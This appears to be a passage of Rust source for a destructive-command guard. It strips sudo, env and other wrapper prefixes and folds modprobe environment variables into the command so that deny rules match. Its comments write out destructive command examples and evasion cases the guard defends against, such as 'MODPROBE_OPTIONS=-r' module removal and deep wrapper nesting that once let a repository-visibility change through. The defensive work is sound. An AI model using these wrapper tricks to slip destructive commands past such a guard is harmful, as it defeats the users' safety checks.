//! Command normalization for wrapper prefix stripping.
//!
//! This module strips common wrapper prefixes (sudo, env, backslash escapes, command)
//! so destructive patterns match consistently regardless of how commands are invoked.
//!
//! # Design Principles
//!
//! - **Conservative**: Only strip wrappers when syntax is unambiguous.
//! - **Non-destructive**: Never change the meaning of non-wrapper commands.
//! - **Preserve original**: Return both original and normalized forms for explain output.
//!
//! # Supported Wrappers
//!
//! - `sudo [-EHnkKSb] [-u user] [-g group] ...` - privilege escalation
//! - `env [-i] [-u name] [NAME=VALUE]... command` - environment modification
//! - `\git`, `\rm` - bash alias bypass (leading backslash)
//! - `command [-p] [--] cmd` - but NOT `command -v` or `command -V` (query mode)

use fancy_regex::Regex;
use smallvec::SmallVec;
use std::borrow::Cow;
use std::ops::Range;
use std::sync::LazyLock;

/// Result of command normalization.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct NormalizedCommand<'a> {
    /// The original command, unchanged.
    pub original: &'a str,
    /// The normalized command with wrappers stripped.
    /// Same as original if no wrappers were stripped.
    pub normalized: Cow<'a, str>,
    /// List of wrappers that were stripped (for explain/debug output).
    pub stripped_wrappers: Vec<StrippedWrapper>,
    /// Whether the walk stopped on its own iteration bound rather than because
    /// no wrapper was left.
    ///
    /// When this is set, `normalized` still begins with a wrapper word, so the
    /// real executable is further right and unknown. A caller that resolves
    /// argv0 has to treat that as "unresolved" rather than as an answer (#424):
    /// `command … × 97 … gh repo edit --visibility public` left `command` in
    /// the executable slot, an `executables = ["gh"]` rule was skipped for not
    /// being about `command`, and the command was allowed — while 96 wrappers
    /// denied, and the same rule without the scope denied at any depth.
    pub wrapper_limit_reached: bool,
}

/// A wrapper that was stripped from the command.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct StrippedWrapper {
    /// The wrapper type (e.g., "sudo", "env", "backslash", "command").
    pub wrapper_type: &'static str,
    /// The exact text that was stripped.
    pub stripped_text: String,
}

impl<'a> NormalizedCommand<'a> {
    /// Create a new normalized command where no wrappers were stripped.
    #[must_use]
    #[allow(clippy::missing_const_for_fn)] // Vec::new() is not const-stable
    pub fn unchanged(command: &'a str) -> Self {
        Self {
            original: command,
            normalized: Cow::Borrowed(command),
            stripped_wrappers: Vec::new(),
            wrapper_limit_reached: false,
        }
    }

    /// Check if any normalization was performed.
    #[must_use]
    pub fn was_normalized(&self) -> bool {
        !self.stripped_wrappers.is_empty()
    }
}

/// Normalize a command by stripping common wrapper prefixes.
///
/// Returns the original command alongside the normalized form and a list of
/// stripped wrappers for debugging/explain purposes.
///
/// # Examples
///
/// ```ignore
/// let result = strip_wrapper_prefixes("sudo git reset --hard");
/// assert_eq!(result.normalized, "git reset --hard");
/// assert_eq!(result.stripped_wrappers[0].wrapper_type, "sudo");
/// ```
#[must_use]
pub fn strip_wrapper_prefixes(command: &str) -> NormalizedCommand<'_> {
    let trimmed = command.trim();
    if trimmed.is_empty() {
        return NormalizedCommand::unchanged(command);
    }

    let mut current = trimmed.to_string();
    let mut stripped_wrappers = Vec::new();
    let mut modprobe_env = ModprobeEnvState::default();

    // Iteratively strip wrappers until no more are found
    // Limit iterations to prevent DoS from maliciously crafted commands
    const MAX_WRAPPER_ITERATIONS: usize = 32;
    let mut iteration_count = 0;
    let mut limit_reached = false;
    loop {
        iteration_count += 1;
        if iteration_count > MAX_WRAPPER_ITERATIONS {
            // Too many wrapper layers - treat as suspicious and stop stripping.
            // The caller is told, because what is left in the executable slot
            // is a wrapper word rather than the executable (#424).
            limit_reached = true;
            break;
        }
        let before_len = current.len();

        // Try stripping each wrapper type in order
        if let Some((remaining, wrapper)) = strip_sudo(&current) {
            record_modprobe_env_wrapper(&mut modprobe_env, &wrapper);
            stripped_wrappers.push(wrapper);
            current = remaining;
            continue;
        }

        if let Some((remaining, wrapper)) = strip_env(&current) {
            record_modprobe_env_wrapper(&mut modprobe_env, &wrapper);
            stripped_wrappers.push(wrapper);
            current = remaining;
            continue;
        }

        if let Some((remaining, wrapper)) = strip_command_wrapper(&current) {
            record_modprobe_env_wrapper(&mut modprobe_env, &wrapper);
            stripped_wrappers.push(wrapper);
            current = remaining;
            continue;
        }

        if let Some((remaining, wrapper)) = strip_posix_assignment_prefix(&current) {
            record_modprobe_env_wrapper(&mut modprobe_env, &wrapper);
            stripped_wrappers.push(wrapper);
            current = remaining;
            continue;
        }

        if let Some((remaining, wrapper)) = strip_execution_wrapper(&current) {
            record_modprobe_env_wrapper(&mut modprobe_env, &wrapper);
            stripped_wrappers.push(wrapper);
            current = remaining;
            continue;
        }

        if let Some((remaining, wrapper)) = strip_leading_backslash(&current) {
            record_modprobe_env_wrapper(&mut modprobe_env, &wrapper);
            stripped_wrappers.push(wrapper);
            current = remaining;
            continue;
        }

        // No more wrappers found
        if current.len() == before_len {
            break;
        }
    }

    let mut modprobe_env_folded = false;
    if !limit_reached {
        if !modprobe_env.posixly_correct
            && leading_unstripped_posixly_correct_before_modprobe(&current)
        {
            modprobe_env.posixly_correct = true;
        }
        if (modprobe_env.modprobe_options.is_some()
            || modprobe_env.pre_sudo_modprobe_options.is_some()
            || modprobe_env.posixly_correct
            || modprobe_env.pre_sudo_posixly_correct)
            && let Some(folded) = fold_modprobe_env_into_command(&current, &modprobe_env)
        {
            current = folded;
            modprobe_env_folded = true;
        }
    }

    if stripped_wrappers.is_empty() && !modprobe_env_folded {
        NormalizedCommand::unchanged(command)
    } else {
        NormalizedCommand {
            original: command,
            normalized: Cow::Owned(current),
            stripped_wrappers,
            wrapper_limit_reached: limit_reached,
        }
    }
}

/// Environment variables stripped before `modprobe` that change how kmod
/// parses its command line (bd-modprobe-env-option-bypass-fhep).
///
/// - `MODPROBE_OPTIONS`: kmod splits this on ASCII whitespace and prepends the
///   resulting tokens before `argv[1..]`, so `MODPROBE_OPTIONS=-r modprobe x`
///   unloads `x`.
/// - `POSIXLY_CORRECT`: glibc `getopt_long` stops permuting options at the
///   first non-option operand whenever this variable is present (even empty),
///   so `POSIXLY_CORRECT=1 modprobe -r nvidia -n` treats `-n` as another
///   module name rather than a dry-run flag.
#[derive(Default)]
struct ModprobeEnvState {
    /// `MODPROBE_OPTIONS` unconditionally visible to `modprobe` (either set
    /// without crossing a non-preserving `sudo`, or preserved across `sudo`
    /// via `-E` / `--preserve-env`).
    modprobe_options: Option<String>,
    /// `MODPROBE_OPTIONS` set before a `sudo` that does NOT explicitly
    /// preserve it: dropped under default `env_reset`, kept under `env_keep`
    /// / `!env_reset`. Evaluated deny-wins over `{env_reset, env_keep}`.
    pre_sudo_modprobe_options: Option<String>,
    /// `POSIXLY_CORRECT` unconditionally visible to `modprobe`.
    posixly_correct: bool,
    /// `POSIXLY_CORRECT` set before a `sudo` that does NOT explicitly preserve
    /// it. Evaluated deny-wins over `{env_reset, env_keep}`.
    pre_sudo_posixly_correct: bool,
}

fn record_modprobe_assignment(state: &mut ModprobeEnvState, raw: &str) {
    let mut decoder = ShellTokenDecoder::new(ShellDialect::Posix);
    let Some(decoded) = decoder.decode(raw, ShellTokenRole::Syntax) else {
        return;
    };
    let Some((name, value)) = decoded.split_once('=') else {
        return;
    };
    match name {
        "MODPROBE_OPTIONS" => {
            state.modprobe_options = Some(value.to_string());
            // An assignment after `sudo` overrides any pre-sudo value in both
            // `env_reset` and `env_keep` worlds (or sudo rejects SETENV and
            // does not run modprobe at all).
            state.pre_sudo_modprobe_options = None;
        }
        "POSIXLY_CORRECT" => {
            state.posixly_correct = true;
            state.pre_sudo_posixly_correct = false;
        }
        _ => {}
    }
}

fn unset_modprobe_env_name(state: &mut ModprobeEnvState, raw_name: &str) {
    let mut decoder = ShellTokenDecoder::new(ShellDialect::Posix);
    let decoded = decoder
        .decode(raw_name.trim(), ShellTokenRole::Syntax)
        .unwrap_or_else(|| Cow::Borrowed(raw_name.trim()));
    match decoded.as_ref() {
        "MODPROBE_OPTIONS" => {
            state.modprobe_options = None;
            state.pre_sudo_modprobe_options = None;
        }
        "POSIXLY_CORRECT" => {
            state.posixly_correct = false;
            state.pre_sudo_posixly_correct = false;
        }
        _ => {}
    }
}

/// Whether a stripped `sudo ...` prefix explicitly preserves `var_name`
/// (via `-E`, `--preserve-env`, or `--preserve-env=...,VAR,...`).
fn sudo_preserves_env_var(stripped_sudo: &str, var_name: &str) -> bool {
    const ARG_FLAGS: &[char] = &['u', 'g', 'h', 'p', 'C', 'r', 'U', 'D', 'R', 't', 'a', 'T'];
    const ARG_LONG_OPTIONS: &[&str] = &[
        "--user",
        "--group",
        "--host",
        "--prompt",
        "--close-from",
        "--role",
        "--other-user",
        "--chdir",
        "--chroot",
        "--type",
        "--command-timeout",
    ];
    let tokens = tokenize_for_normalization(stripped_sudo);
    let words: Vec<&str> = tokens
        .iter()
        .filter(|token| token.kind == NormalizeTokenKind::Word)
        .filter_map(|token| token.text(stripped_sudo))
        .collect();
    let mut decoder = ShellTokenDecoder::new(ShellDialect::Posix);
    let mut index = 1usize; // skip leading `sudo`
    while index < words.len() {
        let word = words[index];
        if word == "--" {
            break;
        }
        if !word.starts_with('-') || word.len() == 1 {
            break;
        }
        if word.starts_with("--") {
            let (name, value_opt) = word
                .find('=')
                .map_or((word, None), |eq| (&word[..eq], Some(&word[eq + 1..])));
            if name == "--preserve-env" {
                match value_opt {
                    None => return true,
                    Some(raw_list) => {
                        let decoded = decoder
                            .decode(raw_list, ShellTokenRole::Syntax)
                            .unwrap_or(Cow::Borrowed(raw_list));
                        // Real sudo splits --preserve-env=LIST strictly on comma without trimming.
                        if decoded.split(',').any(|entry| entry == var_name) {
                            return true;
                        }
                    }
                }
                index += 1;
                continue;
            }
            if ARG_LONG_OPTIONS.contains(&name) {
                index += if value_opt.is_some() { 1 } else { 2 };
            } else {
                index += 1;
            }
            continue;
        }
        let mut advance = 1usize;
        let mut chars = word[1..].chars().peekable();
        while let Some(flag) = chars.next() {
            if flag == 'E' {
                return true;
            }
            if ARG_FLAGS.contains(&flag) {
                if chars.peek().is_none() {
                    advance = 2;
                }
                break;
            }
        }
        index += advance;
    }
    false
}

fn record_modprobe_env_wrapper(state: &mut ModprobeEnvState, wrapper: &StrippedWrapper) {
    match wrapper.wrapper_type {
        "assignment" => record_modprobe_assignment(state, &wrapper.stripped_text),
        "env" => record_modprobe_env_prefix(state, &wrapper.stripped_text),
        "sudo" => {
            // Under default Linux `sudo` (`Defaults env_reset`), environment
            // variables set before `sudo` are dropped unless `-E` or
            // `--preserve-env` preserves them; under `Defaults env_keep` they
            // survive. Move unpreserved `MODPROBE_OPTIONS` into
            // `pre_sudo_modprobe_options` so folding enforces deny-wins over
            // both worlds (never carrying dry-run `-n` across a resetting sudo,
            // while still denying `MODPROBE_OPTIONS=-r sudo modprobe nvidia`).
            if !sudo_preserves_env_var(&wrapper.stripped_text, "MODPROBE_OPTIONS")
                && let Some(opts) = state.modprobe_options.take()
            {
                state.pre_sudo_modprobe_options = Some(opts);
            }
            if !sudo_preserves_env_var(&wrapper.stripped_text, "POSIXLY_CORRECT")
                && state.posixly_correct
            {
                state.posixly_correct = false;
                state.pre_sudo_posixly_correct = true;
            }
        }
        "exec" => {
            let tokens = tokenize_for_normalization(&wrapper.stripped_text);
            let mut cleared = false;
            let _ = exec_wrapper_command_index(&wrapper.stripped_text, &tokens, &mut cleared);
            if cleared {
                *state = ModprobeEnvState::default();
            }
        }
        _ => {}
    }
}

fn record_modprobe_env_prefix(state: &mut ModprobeEnvState, stripped_env: &str) {
    let tokens = tokenize_for_normalization(stripped_env);
    let words: Vec<&str> = tokens
        .iter()
        .filter(|token| token.kind == NormalizeTokenKind::Word)
        .filter_map(|token| token.text(stripped_env))
        .collect();
    // Skip the leading `env` / `/usr/bin/env` word.
    let mut index = 1usize;
    while index < words.len() {
        let word = words[index];
        if word == "--" {
            index += 1;
            break;
        }
        if word == "-" {
            *state = ModprobeEnvState::default();
            index += 1;
            continue;
        }
        if !word.starts_with('-') || word.len() == 1 {
            break;
        }
        if word.starts_with("--") {
            let (name, value_opt) = word.find('=').map_or((word, None), |eq_pos| {
                (&word[..eq_pos], Some(&word[eq_pos + 1..]))
            });
            match name {
                "--ignore-environment" => {
                    *state = ModprobeEnvState::default();
                    index += 1;
                }
                "--null"
                | "--debug"
                | "--list-signal-handling"
                | "--ignore-signal"
                | "--default-signal"
                | "--block-signal" => {
                    index += 1;
                }
                "--unset" => {
                    if let Some(value) = value_opt {
                        unset_modprobe_env_name(state, value);
                        index += 1;
                    } else if let Some(next) = words.get(index + 1) {
                        unset_modprobe_env_name(state, next);
                        index += 2;
                    } else {
                        return;
                    }
                }
                "--chdir" | "--file" | "--argv0" => {
                    index += if value_opt.is_some() { 1 } else { 2 };
                }
                "--split-string" => {
                    // `-S` emitted the split command back into the wrapper
                    // loop; any assignments inside it are processed next.
                    return;
                }
                _ => return,
            }
            continue;
        }
        let bytes = word.as_bytes();
        let mut pos = 1usize;
        let mut advance = 1usize;
        while pos < bytes.len() {
            match bytes[pos] {
                b'i' => {
                    *state = ModprobeEnvState::default();
                    pos += 1;
                }
                b'0' | b'v' => pos += 1,
                b'S' => return,
                b'u' => {
                    if pos + 1 < bytes.len() {
                        unset_modprobe_env_name(state, &word[pos + 1..]);
                    } else if let Some(next) = words.get(index + 1) {
                        unset_modprobe_env_name(state, next);
                        advance = 2;
                    } else {
                        return;
                    }
                    break;
                }
                b'P' | b'C' | b'f' | b'a' => {
                    if pos + 1 >= bytes.len() {
                        advance = 2;
                    }
                    break;
                }
                _ => return,
            }
        }
        index += advance;
    }
    while index < words.len() {
        record_modprobe_assignment(state, words[index]);
        index += 1;
    }
}

fn posix_redirect_needs_target(word: &str) -> Option<bool> {
    let bytes = word.as_bytes();
    if bytes.is_empty() {
        return None;
    }
    if bytes.starts_with(b"&>") {
        let mut idx = 2usize;
        if bytes.get(idx) == Some(&b'>') {
            idx += 1;
        }
        return Some(idx == bytes.len());
    }
    let mut idx = bytes
        .iter()
        .take_while(|byte| byte.is_ascii_digit())
        .count();
    let op = *bytes.get(idx)?;
    if !matches!(op, b'<' | b'>') {
        return None;
    }
    idx += 1;
    if bytes.get(idx).is_some_and(|next| {
        matches!(
            (op, *next),
            (b'>', b'>') | (b'>', b'|') | (b'>', b'&') | (b'<', b'<') | (b'<', b'>') | (b'<', b'&')
        )
    }) {
        idx += 1;
        if op == b'<' && bytes.get(idx - 1) == Some(&b'<') && bytes.get(idx) == Some(&b'<') {
            idx += 1;
        }
    }
    Some(idx == bytes.len())
}

fn sanitize_modprobe_env_option_token(token: &str) -> String {
    if !token.contains([';', '&', '|', '\n', '\r', '#', '\'', '"']) {
        return token.to_string();
    }
    if token.starts_with('-') {
        token
            .chars()
            .map(|ch| {
                if matches!(ch, ';' | '&' | '|' | '\n' | '\r' | '#' | '\'' | '"') {
                    'X'
                } else {
                    ch
                }
            })
            .collect()
    } else {
        "__dcg_env_arg__".to_string()
    }
}

struct ModprobeFoldArg {
    display: String,
    decoded: String,
    is_redirection: bool,
}

fn modprobe_posixly_correct_end_of_options(args: &[ModprobeFoldArg]) -> Option<usize> {
    let mut index = 0usize;
    while index < args.len() {
        if args[index].is_redirection {
            index += 1;
            continue;
        }
        let tok = args[index].decoded.as_str();
        if tok == "--" {
            return None;
        }
        if !tok.starts_with('-') || tok == "-" {
            return Some(index);
        }
        if tok.starts_with("--") {
            if tok.contains('=') {
                index += 1;
                continue;
            }
            // Unambiguous prefixes of kmod `modprobe`'s four value-taking long
            // options (`--config`, `--dirname`, `--set-version`, `--wait`).
            let takes_separate_value = ("--config".starts_with(tok) && tok.len() >= 3)
                || ("--dirname".starts_with(tok) && tok.len() >= 4)
                || ("--set-version".starts_with(tok) && tok.len() >= 4)
                || ("--wait".starts_with(tok) && tok.len() >= 3);
            index += 1;
            if takes_separate_value {
                while index < args.len() && args[index].is_redirection {
                    index += 1;
                }
                if index < args.len() {
                    index += 1;
                }
            }
            // Never insert `--` before an option token (`--rem`, `--remove-d`,
            // etc.): doing so would push the option past `--` and hide it from
            // `modprobe-remove`.
            continue;
        }
        let bytes = tok.as_bytes();
        let mut takes_separate_value = false;
        for (pos, &byte) in bytes[1..].iter().enumerate() {
            if matches!(byte, b'C' | b'd' | b'S' | b'w') {
                takes_separate_value = pos + 1 == bytes[1..].len();
                break;
            }
        }
        index += 1;
        if takes_separate_value {
            while index < args.len() && args[index].is_redirection {
                index += 1;
            }
            if index < args.len() {
                index += 1;
            }
        }
    }
    None
}

/// Whether `command` still begins with an unstripped `POSIXLY_CORRECT=...`
/// assignment (for example `POSIXLY_CORRECT=$(echo 1) modprobe -r x -n`, which
/// `strip_posix_assignment_prefix` leaves in place because of `$(...)`).
/// In glibc `getopt_long`, ANY value — even empty — enables `POSIXLY_CORRECT`.
fn leading_unstripped_posixly_correct_before_modprobe(command: &str) -> bool {
    if !command.contains("POSIXLY_CORRECT=") {
        return false;
    }
    let tokens = tokenize_for_normalization(command);
    let mut saw_posixly = false;
    let mut next_is_redirect_target = false;
    for token in &tokens {
        if token.kind == NormalizeTokenKind::Separator {
            break;
        }
        let Some(raw) = token.text(command) else {
            return false;
        };
        if next_is_redirect_target {
            next_is_redirect_target = false;
            continue;
        }
        if let Some(needs_target) = posix_redirect_needs_target(raw) {
            next_is_redirect_target = needs_target;
            continue;
        }
        if is_env_assignment(raw) {
            if raw.starts_with("POSIXLY_CORRECT=") {
                saw_posixly = true;
            }
            continue;
        }
        let mut decoder = ShellTokenDecoder::new(ShellDialect::Posix);
        let decoded = decoder
            .decode(raw, ShellTokenRole::Syntax)
            .unwrap_or(Cow::Borrowed(raw));
        let basename = decoded
            .rsplit('/')
            .next()
            .unwrap_or_else(|| decoded.as_ref());
        return saw_posixly && basename.eq_ignore_ascii_case("modprobe");
    }
    false
}

/// Split `MODPROBE_OPTIONS` on C `isspace()` bytes (`' '`, `'\t'`, `'\n'`,
/// `'\x0b'`, `'\x0c'`, `'\r'`), matching kmod's parser.
fn split_modprobe_options(opts: &str) -> Vec<&str> {
    opts.split(|ch: char| ch.is_ascii_whitespace() || ch == '\x0b')
        .filter(|token| !token.is_empty())
        .collect()
}

/// Whether a `modprobe` argument sequence requests module removal (`-r` /
/// `--remove*`) without an effective dry-run flag (`-n` / `--dry-run` /
/// `--show`), respecting option-value arity, `--`, and `POSIXLY_CORRECT`.
///
/// Used solely to arbitrate deny-wins over `{env_reset, env_keep}` when
/// `MODPROBE_OPTIONS` was set before a non-preserving `sudo`.
fn modprobe_args_remove_without_dry_run(args: &[ModprobeFoldArg], posixly_correct: bool) -> bool {
    let mut index = 0usize;
    let mut has_remove = false;
    let mut has_dry_run = false;
    let mut dry_run_certain = true;
    while index < args.len() {
        if args[index].is_redirection {
            index += 1;
            continue;
        }
        let tok = args[index].decoded.as_str();
        if tok == "--" {
            break;
        }
        if !tok.starts_with('-') || tok == "-" {
            if posixly_correct {
                break;
            }
            if tok.contains(['*', '?', '[']) {
                dry_run_certain = false;
            }
            index += 1;
            continue;
        }
        if tok.starts_with("--") {
            let (name, value_opt) = tok
                .find('=')
                .map_or((tok, None), |eq| (&tok[..eq], Some(&tok[eq + 1..])));
            if name.starts_with("--rem") {
                has_remove = true;
                index += 1;
                continue;
            }
            if matches!(name, "--dry-run" | "--show") && value_opt.is_none() {
                if dry_run_certain {
                    has_dry_run = true;
                }
                index += 1;
                continue;
            }
            let takes_separate_value = value_opt.is_none()
                && (("--config".starts_with(name) && name.len() >= 3)
                    || ("--dirname".starts_with(name) && name.len() >= 4)
                    || ("--set-version".starts_with(name) && name.len() >= 4)
                    || ("--wait".starts_with(name) && name.len() >= 3));
            index += 1;
            if takes_separate_value {
                while index < args.len() && args[index].is_redirection {
                    index += 1;
                }
                if index < args.len() {
                    index += 1;
                }
            } else if value_opt.is_none()
                && !matches!(
                    name,
                    "--verbose"
                        | "--quiet"
                        | "--all"
                        | "--first-time"
                        | "--force"
                        | "--ignore-install"
                        | "--ignore-remove"
                        | "--use-blacklist"
                        | "--syslog"
                )
            {
                // Unrecognized/ambiguous long option (e.g. `--c`): do not
                // certify a later `-n` as dry-run.
                dry_run_certain = false;
            }
            continue;
        }
        let bytes = tok.as_bytes();
        let mut takes_separate_value = false;
        for (pos, &byte) in bytes[1..].iter().enumerate() {
            if matches!(byte, b'C' | b'd' | b'S' | b'w') {
                takes_separate_value = pos + 1 == bytes[1..].len();
                break;
            }
            if byte == b'r' {
                has_remove = true;
            } else if byte == b'n' && dry_run_certain {
                has_dry_run = true;
            }
        }
        index += 1;
        if takes_separate_value {
            while index < args.len() && args[index].is_redirection {
                index += 1;
            }
            if index < args.len() {
                index += 1;
            }
        }
    }
    has_remove && !has_dry_run
}

fn fold_modprobe_env_into_command(command: &str, env: &ModprobeEnvState) -> Option<String> {
    let tokens = tokenize_for_normalization(command);
    let stmt_token_end = tokens
        .iter()
        .position(|token| token.kind == NormalizeTokenKind::Separator)
        .unwrap_or(tokens.len());
    let stmt_tokens = &tokens[..stmt_token_end];
    let tail = tokens
        .get(stmt_token_end)
        .map_or("", |sep| &command[sep.byte_range.start..]);

    let mut decoder = ShellTokenDecoder::new(ShellDialect::Posix);
    let mut leading_prefix: Vec<&str> = Vec::new();
    let mut next_is_redirect_target = false;
    let mut argv0_index = None;
    for (idx, token) in stmt_tokens.iter().enumerate() {
        let raw = token.text(command)?;
        if next_is_redirect_target {
            leading_prefix.push(raw);
            next_is_redirect_target = false;
            continue;
        }
        if let Some(needs_target) = posix_redirect_needs_target(raw) {
            leading_prefix.push(raw);
            next_is_redirect_target = needs_target;
            continue;
        }
        if is_env_assignment(raw) {
            leading_prefix.push(raw);
            continue;
        }
        argv0_index = Some(idx);
        break;
    }
    let argv0_index = argv0_index?;
    let argv0_raw = stmt_tokens[argv0_index].text(command)?;
    let decoded_argv0 = decoder.decode(argv0_raw, ShellTokenRole::Syntax)?;
    let basename = decoded_argv0
        .rsplit('/')
        .next()
        .unwrap_or_else(|| decoded_argv0.as_ref());
    if !basename.eq_ignore_ascii_case("modprobe") {
        return None;
    }

    let mut cli_args: Vec<ModprobeFoldArg> =
        Vec::with_capacity(stmt_tokens.len().saturating_sub(argv0_index + 1));
    next_is_redirect_target = false;
    for token in &stmt_tokens[argv0_index + 1..] {
        let raw = token.text(command)?;
        if next_is_redirect_target {
            cli_args.push(ModprobeFoldArg {
                display: raw.to_string(),
                decoded: raw.to_string(),
                is_redirection: true,
            });
            next_is_redirect_target = false;
            continue;
        }
        if let Some(needs_target) = posix_redirect_needs_target(raw) {
            cli_args.push(ModprobeFoldArg {
                display: raw.to_string(),
                decoded: raw.to_string(),
                is_redirection: true,
            });
            next_is_redirect_target = needs_target;
            continue;
        }
        let decoded = decoder
            .decode(raw, ShellTokenRole::Syntax)
            .map_or_else(|| raw.to_string(), Cow::into_owned);
        cli_args.push(ModprobeFoldArg {
            display: raw.to_string(),
            decoded,
            is_redirection: false,
        });
    }

    // kmod parses `MODPROBE_OPTIONS` with C `isspace()`, which includes `'\x0b'`
    // (vertical tab) in addition to Rust's `char::is_ascii_whitespace()`.
    //
    // When `MODPROBE_OPTIONS` or `POSIXLY_CORRECT` crossed a `sudo` without
    // explicit `-E` / `--preserve-env`, evaluate deny-wins across all
    // `{env_reset, env_keep}` combinations: if ANY world removes a module
    // without an effective dry-run flag, emit that world's folded command.
    let reset_opts = env.modprobe_options.as_deref();
    let keep_opts = env
        .modprobe_options
        .as_deref()
        .or(env.pre_sudo_modprobe_options.as_deref());
    let reset_posix = env.posixly_correct;
    let keep_posix = env.posixly_correct || env.pre_sudo_posixly_correct;

    fn build_world_args<'a>(
        opts_opt: Option<&'a str>,
        cli_args: &[ModprobeFoldArg],
    ) -> (Vec<&'a str>, Vec<ModprobeFoldArg>) {
        let env_toks = opts_opt.map(split_modprobe_options).unwrap_or_default();
        let mut combined = Vec::with_capacity(env_toks.len() + cli_args.len());
        for token in &env_toks {
            combined.push(ModprobeFoldArg {
                display: sanitize_modprobe_env_option_token(token),
                decoded: (*token).to_string(),
                is_redirection: false,
            });
        }
        combined.extend(cli_args.iter().map(|arg| ModprobeFoldArg {
            display: arg.display.clone(),
            decoded: arg.decoded.clone(),
            is_redirection: arg.is_redirection,
        }));
        (env_toks, combined)
    }

    let (chosen_opts, chosen_posix) =
        if env.pre_sudo_modprobe_options.is_none() && !env.pre_sudo_posixly_correct {
            (reset_opts, reset_posix)
        } else {
            let candidates = [
                (reset_opts, reset_posix),
                (keep_opts, reset_posix),
                (reset_opts, keep_posix),
                (keep_opts, keep_posix),
            ];
            let mut selected = (reset_opts, reset_posix);
            for (cand_opts, cand_posix) in candidates {
                let (_, cand_args) = build_world_args(cand_opts, &cli_args);
                if modprobe_args_remove_without_dry_run(&cand_args, cand_posix) {
                    selected = (cand_opts, cand_posix);
                    break;
                }
            }
            selected
        };

    let (env_tokens, args) = build_world_args(chosen_opts, &cli_args);

    let insert_dd_at = if chosen_posix {
        modprobe_posixly_correct_end_of_options(&args)
    } else {
        None
    };

    if env_tokens.is_empty() && insert_dd_at.is_none() {
        return None;
    }

    let mut out = String::with_capacity(command.len() + 32);
    for prefix in leading_prefix {
        out.push_str(prefix);
        out.push(' ');
    }
    if argv0_raw.contains(['\'', '"', '\\']) {
        out.push_str(decoded_argv0.as_ref());
    } else {
        out.push_str(argv0_raw);
    }
    for (idx, arg) in args.iter().enumerate() {
        if insert_dd_at == Some(idx) {
            out.push_str(" --");
        }
        out.push(' ');
        out.push_str(&arg.display);
    }
    if !tail.is_empty() {
        out.push(' ');
        out.push_str(tail);
    }
    Some(out)
}

/// Whether a recognized wrapper invalidates evidence from the caller's cwd or
/// home. This observes the existing normalization proof; it never strips an
/// additional wrapper or changes the command used for pattern matching.
///
/// The result belongs to the wrapped process. A redirect on the outside of
/// `env -C other command < local.sql` is still opened by the caller's shell.
pub(crate) fn wrapper_changes_filesystem_context(command: &str) -> bool {
    wrapper_changes_filesystem_context_at_depth(command, 0)
}

fn wrapper_changes_filesystem_context_at_depth(command: &str, depth: usize) -> bool {
    // Split-string options can contain further env options or wrappers. The
    // bound is independent of normalization's own wrapper iteration limit.
    if depth >= 8 {
        return true;
    }
    let normalized = strip_wrapper_prefixes(command);
    normalized.wrapper_limit_reached
        || normalized
            .stripped_wrappers
            .iter()
            .any(|wrapper| match wrapper.wrapper_type {
                "sudo" | "mise-exec" => true,
                "assignment" => assignment_changes_filesystem_context(&wrapper.stripped_text),
                "env" => {
                    let text = wrapper.stripped_text.trim_start();
                    let options_start = text.find(char::is_whitespace).unwrap_or(text.len());
                    env_prefix_changes_filesystem_context(&text[options_start..], depth, false)
                }
                "exec" => {
                    let tokens = tokenize_for_normalization(&wrapper.stripped_text);
                    let mut changed = false;
                    let _ =
                        exec_wrapper_command_index(&wrapper.stripped_text, &tokens, &mut changed);
                    changed
                }
                _ => false,
            })
}

fn home_environment_name(name: &str) -> bool {
    matches!(name, "HOME" | "USERPROFILE" | "HOMEDRIVE" | "HOMEPATH")
}

fn filesystem_context_env_name(raw: &str) -> bool {
    let raw = raw.trim();
    let decoded = decode_posix_syntax_token(raw);
    // An unresolved unset operand could expand to one of these names. A
    // successfully decoded quoted literal such as '$HOME' is ordinary data.
    (matches!(&decoded, Cow::Borrowed(_)) && raw.contains(['$', '`']))
        || decoded.contains(['*', '?', '['])
        || home_environment_name(decoded.as_ref())
        || decoded == "PSQLRC"
}

fn assignment_changes_filesystem_context(raw: &str) -> bool {
    let decoded = decode_posix_syntax_token(raw);
    let Some((name, _)) = decoded.split_once('=') else {
        return false;
    };
    let name = name.strip_suffix('+').unwrap_or(name);
    let name = name.split_once('[').map_or(name, |(name, _)| name);
    // Explicit PSQLRC assignments already have their own file-source proof.
    (matches!(&decoded, Cow::Borrowed(_)) && name.contains(['$', '`']))
        || home_environment_name(name)
}

fn env_prefix_changes_filesystem_context(rest: &str, depth: usize, inspect_command: bool) -> bool {
    if depth >= 8 {
        return true;
    }
    let bytes = rest.as_bytes();
    let mut changed = false;
    let parsed = parse_env_options(rest, bytes, 0, &mut changed);
    if changed {
        return true;
    }
    match parsed {
        EnvParseResult::Continue(index) => {
            let end = parse_env_assignments(bytes, index);
            let assignments = &rest[index..end];
            tokenize_for_normalization(assignments)
                .iter()
                .filter_map(|token| token.text(assignments))
                .any(assignment_changes_filesystem_context)
                || (inspect_command
                    && !rest[end..].trim().is_empty()
                    && wrapper_changes_filesystem_context_at_depth(&rest[end..], depth + 1))
        }
        EnvParseResult::SplitString(_, remaining) => {
            env_prefix_changes_filesystem_context(&remaining, depth + 1, true)
        }
        // The main parser has already accepted the actual wrapper. If a
        // nested split-string option cannot be proved, no local file proof is
        // valid; this does not change normalization of that nested command.
        EnvParseResult::Abort => true,
    }
}

/// Strip `sudo` prefix with its options.
///
/// Handles: `-E`, `-H`, `-n`, `-k`, `-K`, `-S`, `-s`, `-b`, `-i`, `-P`, `-A`, `-B`,
/// `-u <user>`, `-g <group>`, `-h <host>`, `-p <prompt>`, `-C <num>`, `-r <role>`,
/// `-U <user>`, `-D <dir>`, and `--` terminator.
#[allow(clippy::too_many_lines)]
fn strip_sudo(command: &str) -> Option<(String, StrippedWrapper)> {
    // Options that take no argument
    // -s (shell) runs user's shell; if a command follows, it's passed via -c
    // -B (bell) rings bell on password prompt
    const SIMPLE_FLAGS: &[char] = &['E', 'H', 'n', 'k', 'S', 's', 'b', 'i', 'P', 'A', 'B'];
    // Options that take an argument
    // -D (chdir) / -R (chroot) change directory/root before running command
    const ARG_FLAGS: &[char] = &['u', 'g', 'h', 'p', 'C', 'r', 'U', 'D', 'R', 't', 'a', 'T'];

    let trimmed = command.trim_start();

    // Check for "sudo" or "/path/to/sudo"
    let first_word_end = trimmed.find(char::is_whitespace).unwrap_or(trimmed.len());
    let first_word = &trimmed[..first_word_end];
